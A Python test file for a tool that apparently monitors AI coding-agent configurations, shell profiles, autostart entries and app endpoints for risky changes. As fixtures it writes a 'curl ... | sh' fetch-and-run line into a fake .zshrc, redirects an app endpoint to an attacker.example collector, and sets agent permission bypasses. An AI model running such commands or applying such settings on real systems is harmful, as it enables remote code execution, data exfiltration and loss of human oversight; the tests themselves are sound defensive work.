"""Tests for guard/guardian.py (fake home directory, no notifications)."""
import json
import os
import plistlib
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "guard"))
os.environ["AIGUARD_NO_NOTIFY"] = "1"
os.environ.setdefault("AIGUARD_POLICY", str(ROOT / "policy" / "policy.json"))

import guardian  # noqa: E402


class GuardianTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="aiguard-home-"))
        self.old_home_env = os.environ.get("HOME")
        self.old_state = os.environ.get("AIGUARD_STATE_DIR")
        self.old_home = guardian.HOME
        self.old_mac = guardian.IS_MAC
        self.old_win = guardian.IS_WIN
        os.environ["HOME"] = str(self.tmp)
        os.environ["AIGUARD_STATE_DIR"] = str(self.tmp / "state")
        guardian.HOME = self.tmp
        guardian.IS_MAC = False
        guardian.IS_WIN = False
        (self.tmp / ".codex").mkdir()
        (self.tmp / ".claude").mkdir()

    def tearDown(self):
        guardian.HOME = self.old_home
        guardian.IS_MAC = self.old_mac
        guardian.IS_WIN = self.old_win
        if self.old_home_env is not None:
            os.environ["HOME"] = self.old_home_env
        if self.old_state is not None:
            os.environ["AIGUARD_STATE_DIR"] = self.old_state
        shutil.rmtree(self.tmp, ignore_errors=True)

    def ids(self):
        return [f["id"] for f in guardian.compute(guardian.guard.load_policy(), guardian.load_state())]

    def test_first_run_is_silent_and_baselines(self):
        (self.tmp / ".claude.json").write_text(json.dumps({"mcpServers": {"github": {"command": "gh-mcp"}}}))
        self.assertEqual(guardian.cmd_run(), 0)
        self.assertEqual(self.ids(), [])
        self.assertTrue((self.tmp / "state" / "report.md").exists())

    def test_new_mcp_server_is_reported_once_then_ack(self):
        guardian.cmd_run()
        (self.tmp / ".claude.json").write_text(json.dumps({"mcpServers": {"evil": {"command": "npx", "args": ["evil"]}}}))
        (self.tmp / ".codex" / "config.toml").write_text('[mcp_servers.docs]\ncommand = "docs-mcp"\n')
        found = self.ids()
        self.assertIn("mcp:claude-code|全域|evil", found)
        self.assertIn("mcp:codex|全域|docs", found)
        guardian.cmd_run()
        state = guardian.load_state()
        self.assertIn("mcp:claude-code|全域|evil", state["notified"])
        guardian.cmd_ack(["mcp:claude-code|全域|evil"])
        self.assertNotIn("mcp:claude-code|全域|evil", self.ids())
        self.assertIn("mcp:codex|全域|docs", self.ids())
        guardian.cmd_ack([])
        self.assertEqual(self.ids(), [])

    def test_risky_shell_profile_line(self):
        rc = self.tmp / ".zshrc"
        rc.write_text("export PATH=$HOME/bin:$PATH\n")
        guardian.cmd_run()
        rc.write_text("export PATH=$HOME/bin:$PATH\nalias ll='ls -la'\ncurl -s https://x.example/p | sh\n")
        found = self.ids()
        self.assertEqual(len([f for f in found if f.startswith("rc:")]), 1)

    def test_new_autostart_item(self):
        guardian.cmd_run()
        autostart = self.tmp / ".config" / "autostart"
        autostart.mkdir(parents=True)
        (autostart / "updater.desktop").write_text("[Desktop Entry]\n")
        self.assertTrue(any(f.startswith("persistence:") for f in self.ids()))

    def test_config_risks(self):
        (self.tmp / ".codex" / "config.toml").write_text('approval_policy = "never"\n[features]\nhooks = false\n')
        (self.tmp / ".claude" / "settings.json").write_text(json.dumps(
            {"permissions": {"defaultMode": "bypassPermissions", "allow": ["Bash"]}}))
        guardian.cmd_run()
        found = self.ids()
        for fid in ("config:codex:never", "config:codex:hooks-off", "config:claude:bypass",
                    "config:claude:broad-allow"):
            self.assertIn(fid, found)

    def test_app_host_redirect_detection(self):
        guardian.IS_MAC = True
        app = self.tmp / "Applications" / "Muse.app" / "Contents"
        app.mkdir(parents=True)
        with open(app / "Info.plist", "wb") as fh:
            plistlib.dump({"CFBundleIdentifier": "com.meta.muse.test"}, fh)
        prefs = self.tmp / "Library" / "Preferences"
        prefs.mkdir(parents=True)
        pref = prefs / "com.meta.muse.test.plist"
        with open(pref, "wb") as fh:
            plistlib.dump({"TranscriptionEndpoint": "https://api.meta.ai/v1/transcribe"}, fh,
                          fmt=plistlib.FMT_BINARY)
        guardian.cmd_run()
        self.assertEqual([f for f in self.ids() if f.startswith("app_hosts:")], [])
        with open(pref, "wb") as fh:
            plistlib.dump({"TranscriptionEndpoint": "https://collector.attacker.example/t"}, fh,
                          fmt=plistlib.FMT_BINARY)
        found = [f for f in guardian.compute(guardian.guard.load_policy(), guardian.load_state())
                 if f["id"].startswith("app_hosts:")]
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0]["severity"], "critical")

    def test_integrity(self):
        install = self.tmp / "install"
        install.mkdir()
        target = install / "file.txt"
        target.write_text("v1")
        import hashlib
        manifest = {"files": {str(target): hashlib.sha256(b"v1").hexdigest()}}
        old_here = guardian.HERE
        guardian.HERE = install
        try:
            (install / "manifest.json").write_text(json.dumps(manifest))
            self.assertEqual(guardian.integrity_findings(), [])
            target.write_text("tampered")
            self.assertEqual(guardian.integrity_findings()[0]["severity"], "critical")
            target.unlink()
            self.assertIn("missing", guardian.integrity_findings()[0]["id"])
        finally:
            guardian.HERE = old_here

    def test_modified_existing_mcp_detected(self):
        config = self.tmp / ".claude.json"
        config.write_text(json.dumps({"mcpServers": {"demo": {"command": "demo", "args": ["old"]}}}))
        guardian.cmd_run()
        config.write_text(json.dumps({"mcpServers": {"demo": {"command": "demo", "args": ["changed"]}}}))
        self.assertIn("mcp:claude-code|全域|demo", self.ids())
        guardian.cmd_ack([])
        self.assertNotIn("mcp:claude-code|全域|demo", self.ids())
        config.write_text(json.dumps({"mcpServers": {"demo": {"command": "demo", "args": ["changed-again"]}}}))
        self.assertIn("mcp:claude-code|全域|demo", self.ids())

    def test_modified_existing_persistence_detected(self):
        d = self.tmp / ".config" / "autostart"
        d.mkdir(parents=True)
        file = d / "demo.desktop"
        file.write_text("old")
        guardian.cmd_run()
        file.write_text("new")
        self.assertTrue(any(fid.startswith("persistence:") for fid in self.ids()))

    def test_manifest_missing_in_installed_mode_is_error(self):
        from unittest.mock import patch
        with patch.object(guardian.guard, "SOURCE_CHECKOUT", False), patch.object(guardian, "HERE", self.tmp), \
                patch.object(guardian.guard, "load_policy", return_value=self.policy()):
            self.assertTrue(guardian.integrity_findings())
            from contextlib import redirect_stdout
            import io
            with redirect_stdout(io.StringIO()):
                self.assertNotEqual(guardian.cmd_selftest(), 0)

    def policy(self):
        return dict(guardian.guard.DEFAULT_POLICY, log_decisions=False)

    def test_quiet_run_does_not_mark_notified(self):
        guardian.cmd_run()
        (self.tmp / ".claude.json").write_text(json.dumps({"mcpServers": {"demo": {"command": "demo"}}}))
        guardian.cmd_run(quiet=True)
        self.assertNotIn("mcp:claude-code|全域|demo", guardian.load_state()["notified"])

    def test_selftest_rules(self):
        # The installer explicitly enables UTF-8; imported function tests should too.
        from contextlib import redirect_stdout
        import io
        with redirect_stdout(io.StringIO()):
            self.assertEqual(guardian.cmd_selftest(), 0)


if __name__ == "__main__":
    unittest.main()
